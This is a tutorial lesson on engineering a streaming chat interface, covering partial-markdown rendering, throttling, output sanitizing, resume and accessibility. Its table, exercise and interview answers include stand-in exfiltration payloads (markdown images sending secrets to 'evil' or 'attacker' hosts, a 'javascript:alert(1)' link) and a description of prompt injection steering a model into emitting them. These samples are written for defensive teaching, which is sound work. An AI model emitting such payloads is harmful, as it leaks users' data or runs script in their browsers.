---
title: Engineering a streaming chat UI
description: Rendering partial markdown safely, throttling re-renders, sanitizing model output, optimistic updates, aborts and reconnection, and accessibility for live regions.
minutes: 15
objectives:
  - Render streaming markdown without flicker or broken code blocks
  - Sanitize model output before rendering it as HTML
  - Throttle UI updates and handle abort and resume
---

## Explain it like I'm 10

**What it is for:** making the chat window smooth, safe and usable while words are still arriving.

**Analogy:** a sign painter painting letters in a shop window while people watch. If the painter starts a box around
a word, the box looks broken until it is finished. A careful painter covers half-done parts so the window never looks
broken. **Partial markdown** is the half-done box: a code block that has opened but not yet closed. **Sanitizing** is
checking the paint for anything dangerous before it goes on the window, because the AI's text might contain hidden
instructions for the browser (a script). **Throttling** means repainting a few times a second instead of after every
single letter, so the painter does not wear out.

**Tiny example:** the model has streamed the opening fence of a code block and one line of code, but not yet the
closing fence. The UI temporarily adds the closing fence so the code block renders properly.

## The problems and the fixes

| Problem | Fix |
|---|---|
| Markdown re-parsed on every token makes the page flicker and lag | Batch tokens and render at most every ~50 ms (`requestAnimationFrame`, or the AI SDK's `experimental_throttle` on `useChat`); memoize finished blocks and re-render only the last one |
| Unclosed code fence or `**` mid-stream renders wrongly | Close open constructs temporarily before rendering (Vercel's Streamdown library does this) |
| Model output contains HTML or `javascript:` links | Never use raw HTML from the model; render markdown with HTML disabled or sanitized (DOMPurify, rehype-sanitize) and allow only http(s) links |
| Prompt-injected images exfiltrate data via the URL (`![x](https://evil/?q=SECRET)`) | Block or proxy external images; allow-list domains |
| Screen readers read every token | Put the streaming message in a region with `aria-live="polite"` and announce on completion, or announce "Assistant is responding" and then the final text |
| User scrolls up to read while text streams | Auto-scroll only if they were at the bottom; show a "jump to latest" button |
| Network drops mid-answer | Keep the partial text; allow resume (`resumable streams` in the AI SDK with a stream store) or regenerate |
| Double submit | Disable input while `status !== "ready"`; give each request an id so the server can deduplicate |

## Runnable: close open markdown for display

```python run
FENCE = "`" * 3                                        # three backticks, built so this lesson's own fences stay intact

def display_safe(partial):
    out = partial
    if out.count(FENCE) % 2 == 1:                      # inside an unfinished code block
        return out + ("" if out.endswith(NL) else NL) + FENCE
    last = out.split(NL)[-1]                           # outside code: balance bold markers on the last line
    if last.count("**") % 2 == 1:
        out += "**"
    return out

NL = chr(10)
stream = ["Here is code:" + NL, FENCE + "python" + NL, "print('hi')", NL + FENCE + NL, "This is **impor", "tant** text."]
shown = ""
for tok in stream:
    shown += tok
    print(repr(display_safe(shown)))
```

The stored message is always the raw text. The fixes apply only to what is displayed while streaming.

## Runnable: throttling

```python run
def throttle(token_times_ms, interval_ms):
    """return the times at which the UI re-renders: at most once per interval, plus a final flush"""
    renders, last = [], None
    for t in token_times_ms:
        if last is None or t - last >= interval_ms:
            renders.append(t); last = t
    if token_times_ms and renders[-1] != token_times_ms[-1]:
        renders.append(token_times_ms[-1])            # always show the final state
    return renders

tokens = list(range(0, 1000, 10))                     # a token every 10 ms
r = throttle(tokens, 50)
print(len(tokens), "tokens ->", len(r), "renders; last at", r[-1])
```

## Exercise: a link sanitizer

Write `safe_links(markdown, allowed_hosts)` that keeps markdown links `[text](url)` only when the URL scheme is
`https` and the host is in `allowed_hosts`. Other links become just their text. Images `![alt](url)` are always
replaced by `[image removed]`. Use `urllib.parse.urlparse`.

```python exercise id=links
import re
from urllib.parse import urlparse

def safe_links(md, allowed_hosts):
    # TODO
    return md

md = ("See [docs](https://docs.example.com/a) and [this](javascript:alert(1)) or "
      "[that](http://docs.example.com/b) and [evil](https://evil.test/x). ![pic](https://evil.test/?q=secret)")
print(safe_links(md, {"docs.example.com"}))
```

```text expect id=links
See [docs](https://docs.example.com/a) and this or that and evil. [image removed]
```

```python solution id=links
import re
from urllib.parse import urlparse

def safe_links(md, allowed_hosts):
    md = re.sub(r"!\[[^\]]*\]\([^)]*\)", "[image removed]", md)
    def repl(m):
        text, url = m.group(1), m.group(2)
        u = urlparse(url)
        if u.scheme == "https" and u.hostname in allowed_hosts:
            return m.group(0)
        return text
    return re.sub(r"\[([^\]]*)\]\(([^()]*(?:\([^)]*\))?[^)]*)\)", repl, md)

md = ("See [docs](https://docs.example.com/a) and [this](javascript:alert(1)) or "
      "[that](http://docs.example.com/b) and [evil](https://evil.test/x). ![pic](https://evil.test/?q=secret)")
print(safe_links(md, {"docs.example.com"}))
```

The URL pattern allows one level of parentheses, so `javascript:alert(1)` is matched as a whole. In production use a
real markdown parser plus a sanitizer instead of regular expressions. The regex version shows the policy.

## Interview check

**Q: Why not render model output with `dangerouslySetInnerHTML`?**
> Model output is untrusted. It can be steered by prompt injection from retrieved documents or user input to emit `<script>`, event handlers or `javascript:` URLs, which is cross-site scripting. Render markdown with raw HTML disabled, sanitize, and allow-list link schemes and hosts.

**Q: How can a markdown image leak data?**
> If injected instructions make the model output `![](https://attacker/?d=<secret>)`, the browser fetches the URL automatically and sends the secret. Block external images, proxy them through an allow-list, or require a click to load.

**Q: The chat UI gets slow on long answers. Why and how do you fix it?**
> Re-parsing and re-rendering the whole markdown on every token is quadratic work. Throttle updates, split the message into blocks and memoize finished ones so only the last block re-renders, and virtualize long conversation lists.

**Q: How do you handle a dropped connection mid-stream?**
> Keep the partial message, detect the failure (no finish event), and offer resume or regenerate. Resumable streams need the server to buffer the stream by id (for example in Redis) so a reconnecting client can continue from where it stopped.

**Q: How do you make streaming text accessible?**
> Avoid announcing every token. Use an `aria-live="polite"` region updated at sentence or completion boundaries, announce state changes ("Assistant is responding", "Response complete"), keep focus in the input, and make Stop and Retry keyboard-reachable buttons with labels.
